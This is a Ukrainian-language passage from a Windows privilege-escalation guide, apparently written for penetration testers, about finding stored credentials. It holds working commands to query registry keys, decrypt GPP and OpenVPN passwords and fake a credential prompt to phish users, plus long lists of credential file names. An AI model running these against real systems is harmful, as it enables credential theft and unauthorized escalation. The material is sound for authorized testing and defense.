Для керування паролями локальних адміністраторів використовуйте [Windows LAPS](https://learn.microsoft.com/en-us/windows-server/identity/laps/laps-concepts-overview). Його сховище на основі каталогу або Entra та засоби контролю доступу відрізняються від власного локального сховища даних; [Ролі Elasticsearch](https://www.elastic.co/guide/en/elasticsearch/reference/current/authorization.html/) так само визначають, чи може автентифікований користувач сховища даних читати певний індекс.

### <span class="translation-source-anchor" id="java-server-plugin-archives-and-credential-reuse"></span>Плагіни серверів Java у архівах і повторне використання облікових даних

Деякі плагіни серверів Java поширюються як архіви JAR у каталозі `plugins` сервера. У читабельному власному плагіні можуть міститися конфігурація або байткод із вбудованими обліковими даними служби. Переглядайте архів лише за наявності дозволу й не виводьте відновлені секрети під час звичайного переліку. Сам шлях до плагіна не доводить наявності секрету, а відновлений пароль служби дає змогу отримати вищі привілеї лише тоді, коли він також дійсний для облікового запису з більшими привілеями. Перевірте ACL відповідних файлів і замініть повторно використані облікові дані на окремі секрети. Див. [посібник PaperMC зі встановлення плагінів](https://docs.papermc.io/paper/adding-plugins/), щоб дізнатися про структуру каталогів, і [документацію Oracle щодо JAR](https://docs.oracle.com/javase/8/docs/technotes/guides/jar/index.html), щоб дізнатися про вміст архіву.

### <span class="translation-source-anchor" id="openfire-embedded-database-credentials"></span>Облікові дані вбудованої бази даних Openfire

Під час встановлення Openfire із вбудованою базою даних файл `openfire.script` може зберігатися в каталозі `Openfire\embedded-db`. Якщо поточний обліковий запис може його читати, перевірте разом записи `OFUSER` і властивість `passwordKey`. У [документації Openfire щодо постачальника облікових даних користувачів](https://download.igniterealtime.org/openfire/docs/latest/documentation/javadoc/org/jivesoftware/openfire/user/DefaultUserProvider.html) зазначено, що паролі можна зберігати у відкритому вигляді або шифрувати ключем, указаним у цій властивості. Відновлений пароль має значення для підвищення привілеїв лише тоді, коли він досі дійсний для облікового запису з вищими привілеями; сама назва файлу не доводить ані наявності доступу на читання, ані повторного використання облікових даних. Шлях слугує орієнтиром для інвентаризації, тому не виводьте вміст бази даних і облікові дані під час звичайного переліку.

Окремий файл `Openfire\conf\openfire.xml` може вказувати налаштовані порти консолі адміністратора та мережевий інтерфейс прив’язки, навіть якщо використовується зовнішня база даних. Зазвичай Openfire прив’язує консоль адміністратора до loopback-інтерфейсу; однак локальний обліковий запис усе одно може звернутися до цієї адреси, якщо прослуховувач запущено. Перевірте фактичний прослуховувач, авторизовану роль адміністратора, політику завантаження плагінів і обліковий запис служби Openfire у комплексі. Адміністратор, який може встановити плагін, може запустити його код у контексті служби; це може надати високі привілеї, якщо служба працює від імені LocalSystem. Однаковий пароль облікового запису або доступний для читання шлях до конфігурації самі по собі не доводять доступу до консолі адміністратора чи можливості виконання коду. Див. [посібник постачальника зі встановлення та керування плагінами](https://download.igniterealtime.org/openfire/docs/latest/documentation/install-guide.html) та [властивість API для завантаження плагінів](https://download.igniterealtime.org/openfire/docs/latest/documentation/javadoc/org/jivesoftware/admin/servlet/PluginServlet.html).

### <span class="translation-source-anchor" id="forensic-management-server-configuration"></span>Конфігурація сервера керування для криміналістичного аналізу

Конфігурації сервера Velociraptor, які зазвичай називаються `server.config.yaml`, можуть містити `CA.private_key` внутрішнього центру сертифікації. Якщо користувач із нижчими привілеями може прочитати цей ключ, він може створити сертифікат клієнта API. Чи призведе це до вищих привілеїв, залежить від ролей користувачів на сервері, доступності API та облікового запису, від імені якого працює сервер або цільовий агент. У конфігурації клієнта містяться інші дані; її виявлення не підтверджує наявності доступу до центру сертифікації сервера. У деяких розгортаннях закритий ключ центру сертифікації зберігають офлайн, тож у доступній для читання конфігурації сервера може не бути ключа підпису.

На сервері Windows перевірте ACL конфігурації **сервера** в каталозі встановлення та будь-яких захищених резервних копій. Одне з можливих розташувань — `%ProgramFiles%\VelociraptorServer\server.config.yaml`; якщо налаштований шлях служби відрізняється, використовуйте його. Переконайтеся, що поточний обліковий запис може прочитати файл і що `CA.private_key` справді присутній. Не виводьте закритий ключ у журнали чи результати переліку. У процесі `config api_client` постачальника використовується ключ ЦС для видачі клієнтського сертифіката, але також потрібна ефективна роль на сервері; її створення або зміна може вимагати доступу на запис до сховища даних чи перезапуску. Наявна привілейована ідентичність сервера може стати шляхом доступу, навіть якщо запис недоступний. Запити API з правами на виконання запускаються в контексті відповідного сервера або агента, який може мати широкі привілеї.

Захищайте конфігурацію сервера та резервні копії за допомогою суворих ACL, за можливості зберігайте ключ підпису ЦС офлайн і обмежуйте ролі API та доступ до слухачів. Див. [документацію API Velociraptor](https://docs.velociraptor.app/docs/server_automation/server_api/) і [рекомендації з налаштування безпеки](https://docs.velociraptor.app/docs/deployment/security/).

### <span class="translation-source-anchor" id="putty-creds"></span>Облікові дані PuTTY

```bash
reg query "HKCU\Software\SimonTatham\PuTTY\Sessions" /s | findstr "HKEY_CURRENT_USER HostName PortNumber UserName PublicKeyFile PortForwardings ConnectionSharing ProxyPassword ProxyUsername" #Check the values saved in each session, user/password could be there
```

Solar-PuTTY — це окремий менеджер сеансів. Його зашифроване сховище за замовчуванням може міститися за адресою `%APPDATA%\SolarWinds\FreeTools\Solar-PuTTY\data.dat`, тоді як експортована резервна копія сеансів може мати назву `sessions-backup.dat` і зберігатися в іншому місці. У [посібнику з експорту SolarWinds](https://thwack.solarwinds.com/discussion/comment/115591) зазначено, що експорти зашифровані паролем і можуть містити сеанси, ключі, сценарії, мітки й зв’язки; у [форумі підтримки](https://thwack.solarwinds.com/discussion/4520/saved-session-lost) вказано розташування сховища за замовчуванням. Спершу перевірте дозволи на файли та шляхи. Сам факт виявлення будь-якого з цих файлів не розкриває його пароль і не доводить, що збережені облікові дані досі дійсні або мають вищі привілеї.

### <span class="translation-source-anchor" id="putty-ssh-host-keys"></span>Ключі хостів SSH у PuTTY

```
reg query HKCU\Software\SimonTatham\PuTTY\SshHostKeys\
```

### <span class="translation-source-anchor" id="ssh-keys-in-registry"></span>Ключі SSH у реєстрі

Закриті ключі SSH можуть зберігатися в розділі реєстру `HKCU\Software\OpenSSH\Agent\Keys`, тож перевірте, чи є там щось цікаве:

```bash
reg query 'HKEY_CURRENT_USER\Software\OpenSSH\Agent\Keys'
```

Якщо в цьому шляху є запис, імовірно, це збережений ключ SSH. Він зберігається в зашифрованому вигляді, але його можна легко розшифрувати за допомогою [https://github.com/ropnop/windows_sshagent_extract](https://github.com/ropnop/windows_sshagent_extract).\
Детальніше про цю техніку: [https://blog.ropnop.com/extracting-ssh-private-keys-from-windows-10-ssh-agent/](https://blog.ropnop.com/extracting-ssh-private-keys-from-windows-10-ssh-agent/)<sup>[[37]](#references)</sup>

Якщо служба `ssh-agent` не запущена, а ви хочете, щоб вона автоматично запускалася під час завантаження, виконайте:

```bash
Get-Service ssh-agent | Set-Service -StartupType Automatic -PassThru | Start-Service
```

> [!TIP]
> Схоже, ця техніка більше не працює. Я спробував створити ключі SSH, додати їх за допомогою `ssh-add` і ввійти через SSH на комп’ютер. Розділ реєстру HKCU\Software\OpenSSH\Agent\Keys відсутній, а Procmon не виявив використання `dpapi.dll` під час автентифікації за допомогою асиметричного ключа.

### <span class="translation-source-anchor" id="unattended-files"></span>Файли автоматичного встановлення

```
C:\Windows\sysprep\sysprep.xml
C:\Windows\sysprep\sysprep.inf
C:\Windows\sysprep.inf
C:\Windows\Panther\Unattended.xml
C:\Windows\Panther\Unattend.xml
C:\Windows\Panther\Unattend\Unattend.xml
C:\Windows\Panther\Unattend\Unattended.xml
C:\Windows\System32\Sysprep\unattend.xml
C:\Windows\System32\Sysprep\unattended.xml
C:\unattend.txt
C:\unattend.inf
dir /s *sysprep.inf *sysprep.xml *unattended.xml *unattend.xml *unattend.txt 2>nul
```

Ці файли також можна шукати за допомогою **metasploit**: _post/windows/gather/enum_unattend_

Приклад вмісту:

```xml
<component name="Microsoft-Windows-Shell-Setup" publicKeyToken="31bf3856ad364e35" language="neutral" versionScope="nonSxS" processorArchitecture="amd64">
    <AutoLogon>
     <Password>U2VjcmV0U2VjdXJlUGFzc3dvcmQxMjM0Kgo==</Password>
     <Enabled>true</Enabled>
     <Username>Administrateur</Username>
    </AutoLogon>

    <UserAccounts>
     <LocalAccounts>
      <LocalAccount wcm:action="add">
       <Password>*SENSITIVE*DATA*DELETED*</Password>
       <Group>administrators;users</Group>
       <Name>Administrateur</Name>
      </LocalAccount>
     </LocalAccounts>
    </UserAccounts>
```

### <span class="translation-source-anchor" id="sam--system-backups"></span>Резервні копії SAM і SYSTEM

```bash
# Usually %SYSTEMROOT% = C:\Windows
%SYSTEMROOT%\repair\SAM
%SYSTEMROOT%\System32\config\RegBack\SAM
%SYSTEMROOT%\System32\config\SAM
%SYSTEMROOT%\repair\system
%SYSTEMROOT%\System32\config\SYSTEM
%SYSTEMROOT%\System32\config\RegBack\system
```

Доступні для читання резервні копії образів Windows (`.wim`) також можуть містити автономні кущі реєстру `SAM`, `SECURITY` і `SYSTEM`. Насамперед перевіряйте доступні локально каталоги резервних копій або образів і переглядайте **імена елементів** образу, перш ніж щось видобувати; сама назва файлу `.wim` не доводить, що в ньому доступні кущі реєстру, а типові образи `install.wim`, `boot.wim` і відновлення часто виявляються хибними зачіпками. Спільний ресурс SMB — це окремий шлях доступу, і його слід перевіряти лише тоді, коли цей ресурс входить до сфери перевірки. Див. [рекомендації Microsoft щодо образів Windows](https://learn.microsoft.com/en-us/windows-hardware/manufacture/desktop/work-with-windows-images) і [довідник із файлів кущів реєстру](https://learn.microsoft.com/en-us/windows/win32/sysinfo/registry-hives).

### <span class="translation-source-anchor" id="cloud-credentials"></span>Облікові дані хмари

```bash
#From user home
.aws\credentials
AppData\Roaming\gcloud\credentials.db
AppData\Roaming\gcloud\legacy_credentials
AppData\Roaming\gcloud\access_tokens.db
.azure\accessTokens.json
.azure\azureProfile.json
```

### <span class="translation-source-anchor" id="mcafee-sitelistxml"></span>Список сайтів McAfee.xml

Знайдіть файл із назвою **SiteList.xml**

### <span class="translation-source-anchor" id="cached-gpp-password"></span>Кешований пароль GPP

Раніше була доступна функція розгортання настроюваних локальних облікових записів адміністратора на групі комп’ютерів за допомогою параметрів групової політики (GPP). Однак цей метод мав серйозні недоліки безпеки. По-перше, об’єкти групової політики (GPO), що зберігалися у вигляді XML-файлів у SYSVOL, були доступні будь-якому користувачеві домену. По-друге, паролі в цих GPP, зашифровані за допомогою AES256 із загальнодоступним стандартним ключем, могли розшифрувати будь-які автентифіковані користувачі. Це створювало серйозний ризик, оскільки могло дозволити користувачам отримати підвищені привілеї.

Щоб зменшити цей ризик, було розроблено функцію пошуку локально кешованих файлів GPP, що містять непорожнє поле "cpassword". Знайшовши такий файл, функція розшифровує пароль і повертає спеціальний об’єкт PowerShell. Цей об’єкт містить відомості про GPP і розташування файлу, що допомагає виявити й усунути цю вразливість безпеки.

Шукайте ці файли в `C:\ProgramData\Microsoft\Group Policy\history` або в _**C:\Documents та Settings\All Users\Application Data\Microsoft\Group Policy\history** (до Windows Vista)_ :

- Groups.xml
- Services.xml
- Scheduledtasks.xml
- DataSources.xml
- Printers.xml
- Drives.xml

**Щоб розшифрувати cPassword:**

```bash
#To decrypt these passwords you can decrypt it using
gpp-decrypt j1Uyj3Vx8TY9LtLZil2uAuZkFQA/4latT76ZwgdHdhw
```

Використання crackmapexec для отримання паролів:

```bash
crackmapexec smb 10.10.10.10 -u username -p pwd -M gpp_autologin
```

### <span class="translation-source-anchor" id="iis-web-config"></span>Конфігурація вебсервера IIS

```bash
Get-Childitem –Path C:\inetpub\ -Include web.config -File -Recurse -ErrorAction SilentlyContinue
```

```bash
C:\Windows\Microsoft.NET\Framework64\v4.0.30319\Config\web.config
type C:\Windows\Microsoft.NET\Framework644.0.30319\Config\web.config | findstr connectionString
C:\inetpub\wwwroot\web.config
```

```bash
Get-Childitem –Path C:\inetpub\ -Include web.config -File -Recurse -ErrorAction SilentlyContinue
Get-Childitem –Path C:\xampp\ -Include web.config -File -Recurse -ErrorAction SilentlyContinue
```

Приклад web.config з обліковими даними:

```xml
<authentication mode="Forms">
    <forms name="login" loginUrl="/admin">
        <credentials passwordFormat = "Clear">
            <user name="Administrator" password="SuperAdminPassword" />
        </credentials>
    </forms>
</authentication>
```

### <span class="translation-source-anchor" id="backup-archives-in-an-iis-webroot"></span>Резервні архіви в кореневому каталозі вебсайту IIS

Старий ZIP-архів резервної копії, розміщений безпосередньо в кореневому каталозі вебсайту, може розкрити попередні файли конфігурації та повторно використовувані облікові дані. Перш ніж вважати це витоком даних, перевірте налаштований фізичний шлях сайту та чи справді архів доступний через HTTP. Шлях за замовчуванням `C:\inetpub\wwwroot` — лише можливий варіант. Швидкий локальний перелік може показати назви й розміри файлів, не відкриваючи архіви:

```powershell
Get-ChildItem -LiteralPath 'C:\inetpub\wwwroot' -File -Filter '*.zip' -ErrorAction SilentlyContinue |
  Where-Object Name -Match 'backup' | Select-Object Name, Length
```

Назва архіву не доводить ані того, що він містить секрет, ані того, що знайдені в ньому облікові дані надають вищі привілеї.

### <span class="translation-source-anchor" id="openvpn-credentials"></span>Облікові дані OpenVPN

```csharp
Add-Type -AssemblyName System.Security
$keys = Get-ChildItem "HKCU:\Software\OpenVPN-GUI\configs"
$items = $keys | ForEach-Object {Get-ItemProperty $_.PsPath}

foreach ($item in $items)
{
  $encryptedbytes=$item.'auth-data'
  $entropy=$item.'entropy'
  $entropy=$entropy[0..(($entropy.Length)-2)]

  $decryptedbytes = [System.Security.Cryptography.ProtectedData]::Unprotect(
    $encryptedBytes,
    $entropy,
    [System.Security.Cryptography.DataProtectionScope]::CurrentUser)

  Write-Host ([System.Text.Encoding]::Unicode.GetString($decryptedbytes))
}
```

### <span class="translation-source-anchor" id="logs"></span>Журнали

```bash
# IIS
C:\inetpub\logs\LogFiles\*

#Apache
Get-Childitem –Path C:\ -Include access.log,error.log -File -Recurse -ErrorAction SilentlyContinue
```

### <span class="translation-source-anchor" id="ask-for-credentials"></span>Запрос облікових даних

Якщо вважаєте, що користувач може їх знати, ви завжди можете **попросити його ввести свої облікові дані або облікові дані іншого користувача** (зверніть увагу: безпосередньо **запитувати** у клієнта **облікові дані** справді **ризиковано**):

```bash
$cred = $host.ui.promptforcredential('Failed Authentication','',[Environment]::UserDomainName+'\'+[Environment]::UserName,[Environment]::UserDomainName); $cred.getnetworkcredential().password
$cred = $host.ui.promptforcredential('Failed Authentication','',[Environment]::UserDomainName+'\\'+'anotherusername',[Environment]::UserDomainName); $cred.getnetworkcredential().password

#Get plaintext
$cred.GetNetworkCredential() | fl
```

### <span class="translation-source-anchor" id="possible-filenames-containing-credentials"></span>**Можливі імена файлів, що містять облікові дані**

Відомі файли, які колись містили **паролі** у **відкритому тексті** або у форматі **Base64**

```bash
$env:APPDATA\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history
vnc.ini, ultravnc.ini, *vnc*
web.config
php.ini httpd.conf httpd-xampp.conf my.ini my.cnf (XAMPP, Apache, PHP)
SiteList.xml #McAfee
ConsoleHost_history.txt #PS-History
*.gpg
*.pgp
*config*.php
elasticsearch.y*ml
kibana.y*ml
*.p12
*.der
*.csr
*.cer
known_hosts
id_rsa
id_dsa
*.ovpn
anaconda-ks.cfg
hostapd.conf
rsyncd.conf
cesi.conf
supervisord.conf
tomcat-users.xml
*.kdbx
*.psafe3
KeePass.config
Ntds.dit
SAM
SYSTEM
FreeSSHDservice.ini
access.log
error.log
server.xml
ConsoleHost_history.txt
setupinfo
setupinfo.bak
key3.db         #Firefox
key4.db         #Firefox
places.sqlite   #Firefox
"Login Data"    #Chrome
Cookies         #Chrome
Bookmarks       #Chrome
History         #Chrome
TypedURLsTime   #IE
TypedURLs       #IE
%SYSTEMDRIVE%\pagefile.sys
%WINDIR%\debug\NetSetup.log
%WINDIR%\repair\sam
%WINDIR%\repair\system
%WINDIR%\repair\software, %WINDIR%\repair\security
%WINDIR%\iis6.log
%WINDIR%\system32\config\AppEvent.Evt
%WINDIR%\system32\config\SecEvent.Evt
%WINDIR%\system32\config\default.sav
%WINDIR%\system32\config\security.sav
%WINDIR%\system32\config\software.sav
%WINDIR%\system32\config\system.sav
%WINDIR%\system32\CCM\logs\*.log
%USERPROFILE%\ntuser.dat
%USERPROFILE%\LocalS~1\Tempor~1\Content.IE5\index.dat
```

#### <span class="translation-source-anchor" id="filename-list-variant-without-the-password-safe-extension"></span>Варіант списку імен файлів без розширення Password Safe

```bash
$env:APPDATA\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history
vnc.ini, ultravnc.ini, *vnc*
web.config
php.ini httpd.conf httpd-xampp.conf my.ini my.cnf (XAMPP, Apache, PHP)
SiteList.xml #McAfee
ConsoleHost_history.txt #PS-History
*.gpg
*.pgp
*config*.php
elasticsearch.y*ml
kibana.y*ml
*.p12
*.der
*.csr
*.cer
known_hosts
id_rsa
id_dsa
*.ovpn
anaconda-ks.cfg
hostapd.conf
rsyncd.conf
cesi.conf
supervisord.conf
tomcat-users.xml
*.kdbx
KeePass.config
Ntds.dit
SAM
SYSTEM
FreeSSHDservice.ini
access.log
error.log
server.xml
ConsoleHost_history.txt
setupinfo
setupinfo.bak
key3.db         #Firefox
key4.db         #Firefox
places.sqlite   #Firefox
"Login Data"    #Chrome
Cookies         #Chrome
Bookmarks       #Chrome
History         #Chrome
TypedURLsTime   #IE
TypedURLs       #IE
%SYSTEMDRIVE%\pagefile.sys
%WINDIR%\debug\NetSetup.log
%WINDIR%\repair\sam
%WINDIR%\repair\system
%WINDIR%\repair\software, %WINDIR%\repair\security
%WINDIR%\iis6.log
%WINDIR%\system32\config\AppEvent.Evt
%WINDIR%\system32\config\SecEvent.Evt
%WINDIR%\system32\config\default.sav
%WINDIR%\system32\config\security.sav
%WINDIR%\system32\config\software.sav
%WINDIR%\system32\config\system.sav
%WINDIR%\system32\CCM\logs\*.log
%USERPROFILE%\ntuser.dat
%USERPROFILE%\LocalS~1\Tempor~1\Content.IE5\index.dat
```

Бази даних Password Safe v3 зазвичай мають розширення `.psafe3`. Вважайте файл із відповідним іменем потенційно зашифрованим сховищем; його наявність не означає, що ви зможете прочитати його, розблокувати або скористатися збереженими обліковими даними. Перевіряючи, де зберігаються такі файли, перегляньте доступні профілі користувачів і налаштовані кореневі каталоги спільного доступу до файлів.

Файл KeePass `.kdbx`, який можна прочитати, так само є лише підказкою про зашифроване сховище. Щоб розблокувати його, потрібен справжній головний пароль, а також будь-який налаштований файл ключа чи фактори облікового запису. Якщо під час перевірки, проведеної з належним дозволом, виявлено пару хешів LM:NT в одному із записів, перевірте, який обліковий запис зазначено, чи є хеш NT актуальним і чи приймає його служба NTLM цільової системи, перш ніж розглядати [автентифікацію за хешем](../ntlm/README.md#pass-the-hash). Запис у сховищі сам по собі не надає прав адміністратора або SYSTEM; також мають бути доступ до віддаленої служби, права облікового запису та окремий етап виконання служби. В інвентаризаційному звіті слід указувати шлях до сховища та можливість читання, а не виводити базу даних чи збережені облікові дані.

Знайдіть усі запропоновані файли:

```
cd C:\
dir /s/b /A:-D RDCMan.settings == *.rdg == *_history* == httpd.conf == .htpasswd == .gitconfig == .git-credentials == Dockerfile == docker-compose.yml == access_tokens.db == accessTokens.json == azureProfile.json == appcmd.exe == scclient.exe == *.gpg$ == *.pgp$ == *config*.php == elasticsearch.y*ml == kibana.y*ml == *.p12$ == *.cer$ == known_hosts == *id_rsa* == *id_dsa* == *.ovpn == tomcat-users.xml == web.config == *.kdbx == *.psafe3 == KeePass.config == Ntds.dit == SAM == SYSTEM == security == software == FreeSSHDservice.ini == sysprep.inf == sysprep.xml == *vnc*.ini == *vnc*.c*nf* == *vnc*.txt == *vnc*.xml == php.ini == https.conf == https-xampp.conf == my.ini == my.cnf == access.log == error.log == server.xml == ConsoleHost_history.txt == pagefile.sys == NetSetup.log == iis6.log == AppEvent.Evt == SecEvent.Evt == default.sav == security.sav == software.sav == system.sav == ntuser.dat == index.dat == bash.exe == wsl.exe 2>nul | findstr /v ".dll"
```

#### <span class="translation-source-anchor" id="search-command-variant-without-the-password-safe-extension"></span>Варіант команди пошуку без розширення Password Safe

```
cd C:\
dir /s/b /A:-D RDCMan.settings == *.rdg == *_history* == httpd.conf == .htpasswd == .gitconfig == .git-credentials == Dockerfile == docker-compose.yml == access_tokens.db == accessTokens.json == azureProfile.json == appcmd.exe == scclient.exe == *.gpg$ == *.pgp$ == *config*.php == elasticsearch.y*ml == kibana.y*ml == *.p12$ == *.cer$ == known_hosts == *id_rsa* == *id_dsa* == *.ovpn == tomcat-users.xml == web.config == *.kdbx == KeePass.config == Ntds.dit == SAM == SYSTEM == security == software == FreeSSHDservice.ini == sysprep.inf == sysprep.xml == *vnc*.ini == *vnc*.c*nf* == *vnc*.txt == *vnc*.xml == php.ini == https.conf == https-xampp.conf == my.ini == my.cnf == access.log == error.log == server.xml == ConsoleHost_history.txt == pagefile.sys == NetSetup.log == iis6.log == AppEvent.Evt == SecEvent.Evt == default.sav == security.sav == software.sav == system.sav == ntuser.dat == index.dat == bash.exe == wsl.exe 2>nul | findstr /v ".dll"
```

```
Get-Childitem –Path C:\ -Include *unattend*,*sysprep* -File -Recurse -ErrorAction SilentlyContinue | where {($_.Name -like "*.xml" -or $_.Name -like "*.txt" -or $_.Name -like "*.ini")}
```

### <span class="translation-source-anchor" id="credentials-in-the-recyclebin"></span>Облікові дані в кошику

Також перевірте кошик на наявність облікових даних

Перевірте доступні записи кошика на наявність видалених резервних копій і архівів конфігурації, а також файлів, в іменах яких прямо згадуються облікові дані. Корисна резервна копія `.7z`, `.zip` або `.rar` може бути кількамісячної давності й мати звичайне ім’я. Windows зберігає початковий шлях і час видалення в записі `$I`, а видалений файл — у відповідному записі `$R`; перш ніж відкривати архів, перевірте метадані та наявність права читання для поточного облікового запису. Видимість залежить від тому, SID користувача та дозволів на файли, тому порожній список не доводить, що відновлюваних резервних копій немає. Вважайте назву архіву приводом для перевірки, а не доказом того, що він містить чинний секрет.

Доступний видалений файл `.pfx` також може бути підказкою щодо **підписування коду** . Якщо він містить доступний закритий ключ, ним можна підписати змінений сценарій PowerShell; [PowerShell вимагає сертифікат підписування коду із закритим ключем](https://learn.microsoft.com/en-us/powershell/module/microsoft.powershell.security/set-authenticodesignature), а [правила видавця AppLocker перевіряють ідентифікатор підписувача та область дії правила](https://learn.microsoft.com/en-us/windows/security/application-security/application-control/app-control-for-business/applocker/understanding-the-publisher-rule-condition-in-applocker). Для виконання від імені іншого облікового запису поточна ідентичність має мати змогу змінити саме цей сценарій, чинне правило має приймати отриманий підпис для сценарію та цільового облікового запису, а завдання за розкладом або інший споживач із вищими привілеями має фактично запускати його. Саме лише ім’я файлу `.pfx`, тема сертифіката або доступний для запису сценарій не підтверджують наявність повного ланцюжка. Перевірте метадані, ACL, політику та команду завдання за розкладом, перш ніж відкривати матеріали із закритим ключем або запускати завдання.

Також перевірте доступні бази даних профілів клієнтів обміну повідомленнями, нотатки й отримані файли на наявність підказок щодо облікових даних. Експорт ключа відновлення BitLocker може зберігатися у форматі HTML або TXT, іноді в іменованому архіві резервної копії. Такі матеріали можуть надати доступ до окремого зашифрованого тому даних зі старішими резервними копіями; перевіряйте том та архів лише за наявності відповідного дозволу. Якщо резервна копія містить `NTDS.dit`, для автономного відновлення облікових даних домену також потрібен відповідний вулик `SYSTEM`, як описано в [процедурі роботи з резервними копіями та привілейованими групами](../active-directory-methodology/privileged-groups-and-token-privileges.md). Самі лише імена файлів і заблокований том не підтверджують наявність придатного ключа відновлення чи резервної копії домену.

Щоб **відновити паролі** , збережені кількома програмами, можна скористатися: [http://www.nirsoft.net/password_recovery_tools.html](http://www.nirsoft.net/password_recovery_tools.html)

### <span class="translation-source-anchor" id="inside-the-registry"></span>У реєстрі

**Інші можливі розділи реєстру з обліковими даними**

```bash
reg query "HKCU\Software\ORL\WinVNC3\Password"
reg query "HKLM\SYSTEM\CurrentControlSet\Services\SNMP" /s
reg query "HKCU\Software\TightVNC\Server"
reg query "HKCU\Software\OpenSSH\Agent\Key"
```

[**Витягування ключів OpenSSH із реєстру.**](https://blog.ropnop.com/extracting-ssh-private-keys-from-windows-10-ssh-agent/)

### <span class="translation-source-anchor" id="browsers-history"></span>Історія браузерів

Слід перевірити бази даних, у яких зберігаються паролі з **Chrome або Firefox** .\
Слід перевірити бази даних, у яких зберігаються паролі з **Chrome, Edge або Firefox** .\
Також перевірте історію, закладки та вибране у браузерах — можливо, там зберігаються **паролі** .

Для стандартного профілю Edge **Default** поточного користувача файл `Login Data` розташований у `%LOCALAPPDATA%\Microsoft\Edge\User Data\Default`, а `Local State` — у батьківському каталозі `User Data`. [Microsoft документує розташування профілю за замовчуванням](https://learn.microsoft.com/en-us/deployedge/edge-learnmore-create-user-directory-vars); інший профіль або політика `UserDataDir` можуть змінити його. Наявність файлів лише вказує на можливе сховище облікових даних: перевірте, чи доступні для читання файли, контекст DPAPI відповідного користувача або інший дозволений матеріал ключа, а також чи належить збережений логін обліковому запису з вищими привілеями. Перелік лише шляхів не обов’язково потребує відкривання бази даних або виведення розшифрованих паролів.

Для Firefox [Mozilla зазначає](https://support.mozilla.org/en-US/kb/recovering-important-data-from-an-old-profile), що `key4.db` і `logins.json` у профілі — це парні файли ключа та зашифрованих логінів. Їхня наявність лише вказує на можливу зачіпку: перевірте, чи доступні для читання обидва файли, чи є збережені записи та чи захищений ключ основним паролем, перш ніж робити висновок, що облікові дані можна використати. Якщо відновлені облікові дані належать доменному обліковому запису, окремо перевірте чинні права цього облікового запису на керування групами, а також [права групи на читання або розшифрування пароля LAPS](../active-directory-methodology/laps.md); самі лише артефакти браузера не підтверджують наявності шляху до прав адміністратора.

Засоби для вилучення паролів із браузерів:

- Mimikatz: `dpapi::chrome`
- [**SharpWeb**](https://github.com/djhohnstein/SharpWeb)
- [**SharpChromium**](https://github.com/djhohnstein/SharpChromium)
- [**SharpDPAPI**](https://github.com/GhostPack/SharpDPAPI)

### <span class="translation-source-anchor" id="com-dll-overwriting"></span>**Перезаписування COM DLL**

**Component Object Model (COM)** — це технологія, вбудована в операційну систему Windows, яка забезпечує **взаємодію** між програмними компонентами, написаними різними мовами. Кожен компонент COM **ідентифікується за допомогою ідентифікатора класу (CLSID)** , а кожен компонент надає функціональність через один або кілька інтерфейсів, визначених за допомогою ідентифікаторів інтерфейсів (IID).

Класи та інтерфейси COM визначаються в реєстрі відповідно за адресами **HKEY\CLASSES\ROOT\CLSID** та **HKEY\CLASSES\ROOT\Interface** . Цей реєстр створюється шляхом об’єднання **HKEY\LOCAL\MACHINE\Software\Classes** + **HKEY\CURRENT\USER\Software\Classes** = **HKEY\CLASSES\ROOT.**

У CLSID цього реєстру можна знайти дочірній розділ реєстру **InProcServer32** , який містить **значення за замовчуванням** , що вказує на **DLL** , а також значення під назвою **ThreadingModel** , яке може мати значення **Apartment** (однопотокове), **Free** (багатопотокове), **Both** (одно- або багатопотокове) чи **Neutral** (нейтральне до потоків).

![Історія браузерів — перезаписування COM DLL: у CLSID цього реєстру можна знайти дочірній розділ реєстру InProcServer32, який містить значення за замовчуванням, що вказує на DLL, і значення...](<../../images/image (729).png>)

Загалом, якщо ви можете **перезаписати будь-яку DLL** , яку буде виконано, то зможете **підвищити привілеї** , якщо цю DLL буде запущено від імені іншого користувача.

Щоб дізнатися, як зловмисники використовують перехоплення COM як механізм закріплення в системі, дивіться:


{{#ref}}
com-hijacking.md
{{#endref}}

### <span class="translation-source-anchor" id="generic-password-search-in-files-and-registry"></span>**Пошук типових паролів у файлах і реєстрі**

**Пошук вмісту файлів**

```bash
cd C:\ & findstr /SI /M "password" *.xml *.ini *.txt
findstr /si password *.xml *.ini *.txt *.config
findstr /spin "password" *.*
```

**Пошук файлу за заданою назвою**

```bash
dir /S /B *pass*.txt == *pass*.xml == *pass*.ini == *cred* == *vnc* == *.config*
where /R C:\ user.txt
where /R C:\ *.ini
```

**Пошук назв ключів і паролів у реєстрі**

```bash
REG QUERY HKLM /F "password" /t REG_SZ /S /K
REG QUERY HKCU /F "password" /t REG_SZ /S /K
REG QUERY HKLM /F "password" /t REG_SZ /S /d
REG QUERY HKCU /F "password" /t REG_SZ /S /d
```

### <span class="translation-source-anchor" id="tools-that-search-for-passwords"></span>Інструменти для пошуку паролів

[**Плагін MSF-Credentials**](https://github.com/carlospolop/MSF-Credentials) **є плагіном msf** ; я створив його, щоб **автоматично запускати кожен POST-модуль Metasploit, який шукає облікові дані** на комп’ютері-жертві.\
[**Winpeas**](https://github.com/carlospolop/privilege-escalation-awesome-scripts-suite) автоматично шукає всі файли, що містять паролі, згадані на цій сторінці.\
[**Lazagne**](https://github.com/AlessandroZ/LaZagne) — ще один чудовий інструмент для вилучення паролів із системи.

Інструмент [**SessionGopher**](https://github.com/Arvanaghi/SessionGopher) шукає **сеанси**, **імена користувачів** і **паролі** різних програм, які зберігають ці дані у відкритому вигляді (PuTTY, WinSCP, FileZilla, SuperPuTTY і RDP).

```bash
Import-Module path\to\SessionGopher.ps1;
Invoke-SessionGopher -Thorough
Invoke-SessionGopher -AllDomain -o
Invoke-SessionGopher -AllDomain -u domain.com\adm-arvanaghi -p s3cr3tP@ss
```

## <span class="translation-source-anchor" id="leaked-handlers"></span>Витік обробників

Уявіть, що **процес, який працює від імені SYSTEM, відкриває новий процес** (`OpenProcess()`) із **повним доступом**. Той самий процес **також створює новий процес** (`CreateProcess()`) **з низькими привілеями, але з успадкуванням усіх відкритих дескрипторів головного процесу**.\
Тоді, якщо ви маєте **повний доступ до процесу з низькими привілеями**, ви можете отримати **відкритий дескриптор створеного привілейованого процесу** , відкритий за допомогою `OpenProcess()`, і **впровадити шел-код**.\
[Прочитайте цей приклад, щоб дізнатися більше про **виявлення та експлуатацію цієї вразливості**.](leaked-handle-exploitation.md)\
